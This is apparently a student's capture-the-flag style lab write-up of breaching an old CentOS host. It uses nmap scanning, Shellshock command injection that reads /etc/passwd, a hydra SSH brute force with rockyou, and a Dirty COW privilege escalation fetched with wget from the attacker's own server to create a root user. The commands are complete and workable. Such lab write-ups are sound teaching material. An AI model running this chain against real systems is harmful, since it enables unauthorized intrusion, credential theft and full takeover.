This lab, we did some breaching. We enumerated the ports it ran on, entered in through a user with a password we found with brute force, and elevated to root.

# Recon

## Passive

For this occasion, passive recon was provided to us. A web server is running a status application for an organization.

## Active

Here, we're gonna wanna run a scan that finds the open ports, the services that are running on them, and the version of those services that are. For this, we use a command we know from a previous lab with our good friend nmap.

`sudo nmap -sV 10.0.5.23 -A`

With this, we found ports 22 and 80 were open. OpenSSH version 5.3 and Apache version 2.2.15 respectively were found. By looking up the apache version, we were able to find that it was distributed with CentOS 6.2.

From there, I then enumerated the target again with another nmap, and sent the results to a text file.

`sudo nmap -Pn -sV --top-ports=100 -oG target.txt 10.0.5.23`

Why? We want to make this a bit more digestible.

# NMap to .csv

We saved the results to a .txt file, so how about we put everything in a google sheet? This is used solely so we can organize our information in an... organized... manner.

We need to install `nmaptocsv`. We can do so with the following on our Kali box:

```
sudo apt-get update
sudo apt install python3-pip
sudo pip install nmaptocsv
```

Using the command works like so:

`nmaptocsv -i target.txt -d ","`

`-i` is our target file path and `-d` is a delimiter we use to split our results into sections. It will output a block of text that we can copy and paste into a sheet. Pasting it normally will put everything into one block, but if we right-click and open the dialog box, we can select `paste special` and select `csv as columns`. This will put everything into their neat little boxes.

# Remote Code Execution

The web server is rather vulnerable to `shellshock`, an older exploit we found on exploit-db. We ran this twice to test it.

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /usr/bin/whoami" 10.0.5.23
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -a" 10.0.5.23
```

The first one here runs the exploit and gives us the whoami output. The second used uname -a to find the kernel version with the major and minor releases. Both of them worked. So, we used them again to find the contents of /etc/passwd, the code behind the cgi-bin status webpage, and ifconfig for knowledge of its network connections. In order, these were:

```
sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd" 10.0.5.23
sudo nmap -sV -p 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /var/www/cgi-bin/status" 10.0.5.23
sudo nmap -sV -p 80 --script http-shellshock -script-args uri=/cgi-bin/status,cmd="echo ; echo ; /sbin/ifconfig" 10.0.5.23
```

# Password Grabbing and Brute Force

In the previous portion, we found a user account. I won't spoil the name here, but we're going to use that with a command to check some weak passwords this account might have. There's a text file floating around the internet and on our Kali device by default called `rockyou.txt.gz` which is used to find passwords based on patterns. Very weak ones, but patterns nonetheless.

`zcat /usr/share/wordlists/rockyou.txt.gz | grep -i [haha you wish] >> passwordz.txt`

We then can `cat passwordz.txt` for some potential passwords. But we don't know which. That's where `hydra` comes in. We can feed Hydra this file and it will test them for us using `ssh`, like so: 

`hydra -l [lol, lmao] -P passwordz.txt 10.0.5.23 -t 4 ssh`

The correct password, if it exists, will be given to us in green text.

We can then `ssh` into the server. We may have a bit of trouble regarding the protocol, since this machine is so old and our Kali so illustrious and new. We can enable legacy `ssh` protocols by doing the following:

```
nano ~/.ssh/config
HostkeyAlgorithms +ssh-rsa
PubkeyAcceptedAlgorithms +ssh-rsa
```

# Escalation to Root

We have a user and we can `ssh` as them, but they're not privileged. Let's do this ourselves. This section is much more command heavy. I advise you open three terminal windows. One of these we'll use to open a server stream, one we'll use to `ssh` as our exploited user, and one we'll use to do more commands as our Kali user.

In our Kali user window:

```
searchsploit Linux Kernel 2.6
searchsploit -m 40839
```

We'll use searchsploit to find an exploit we can use on the kernel version of our targer machine and use a specific exploit, 40839. This will allow us to edit /etc/passwd on the target machine by running our own server.

In our window that we use for the server stream:

`python3 -m http.server 8086`

This window will be untouched from here to keep the server running. In our other Kali terminal, we should `ifconfig` to get our web server's IP.

In our `ssh` session window, this will be a long one:
```
// Making our own directory
mkdir ghost
ls
cd ghost
// Obtaining the exploit from our exploit server
wget http://10.0.99.40:8086/40839.c
cat 40839.c
gcc 40839.c -o cow -lpthread -lcrypt
./cow
// Those commands will ask us to change the password for an account called "firefart". This will then add them into the passwd file.
cat /etc/passwd // here we see firefart as a user
cat /tmp/passwd.bak
su -firefart // if your $ changes to a #, then you're a root user. This exploit creates one, so this should be the case.
id
cat root-flag.txt // These last two were lab objectives, seeing our groups to confirm that we're root and grabbing the root flag.
```

And there you go! You are now an admin. Now to delete root flag to make everyone else mad.

and then restore a snapshot because you're not an asshole